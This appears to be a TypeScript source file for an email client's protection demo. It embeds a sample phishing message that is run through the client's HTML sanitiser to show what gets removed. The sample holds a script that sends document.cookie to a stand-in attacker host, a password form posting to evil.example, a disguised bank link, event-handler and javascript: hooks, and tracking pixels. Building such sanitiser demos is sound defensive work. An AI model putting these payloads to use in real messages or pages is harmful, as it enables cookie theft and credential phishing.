/*
 * Mailfish – a message full of tricks for the protection page. It takes exactly the way of a real
 * message (sanitiser, sandboxed frame, content policy), so what the page shows is what happens and
 * not a drawing of it. Every name in it is reserved for examples; nothing is ever fetched.
 *
 * Copyright (C) 2026 Jan-Maurice Dahlmanns (Bugfish) – GPL-3.0-only.
 */
import type { ProtectionDemo } from '../../shared/types';
import { sanitizeHtml } from './sanitize';
import { Viewer, type ViewTheme } from './viewer';

export const DEMO_HTML = `<html>
<head>
  <link rel="stylesheet" href="https://tracker.example/style.css">
  <style>@import url("https://tracker.example/more.css"); .box { border: 1px solid #c5cbd6; padding: 14px; }</style>
  <script>document.location = "https://evil.example/?c=" + document.cookie;</script>
</head>
<body onload="stealEverything()">
  <div class="box">
    <h2 onclick="run()">Your mailbox is almost full</h2>
    <p>Dear customer, please confirm your account within <b style="color:#b91c1c">24 hours</b>.</p>
    <img src="https://shop.example/banner.png" width="420" height="60" alt="Company logo" onerror="run()">
    <form action="https://evil.example/collect">
      <input type="password" name="password" placeholder="Your password"> <button>Sign in</button>
    </form>
    <p><a href="https://evil.example/login?utm_source=mail">https://www.bank.example/login</a></p>
    <iframe src="https://evil.example/frame.html"></iframe>
    <p><a href="javascript:run()">Unsubscribe</a></p>
    <img src="https://tracker.example/open.gif?you=4711" width="1" height="1">
  </div>
</body>
</html>`;

/** Shows the sample message in the sandbox and tells what the sanitiser took out of it. */
export function protectionDemo(viewer: Viewer, theme: ViewTheme): ProtectionDemo {
  const result = sanitizeHtml(DEMO_HTML, { cidUrl: () => null, remoteImage: () => null, blockTrackers: true, collapseQuotes: false });
  const token = viewer.create({ body: result.html, css: result.css, theme, plain: false, darkReader: false, textSize: 13, inline: [], attachments: new Map(), remote: [] });
  return { url: viewer.urlOf(token), token, source: DEMO_HTML, shown: result.html, removed: result.removed, remoteImages: result.remoteImages, trackersBlocked: result.trackersBlocked, links: result.links };
}
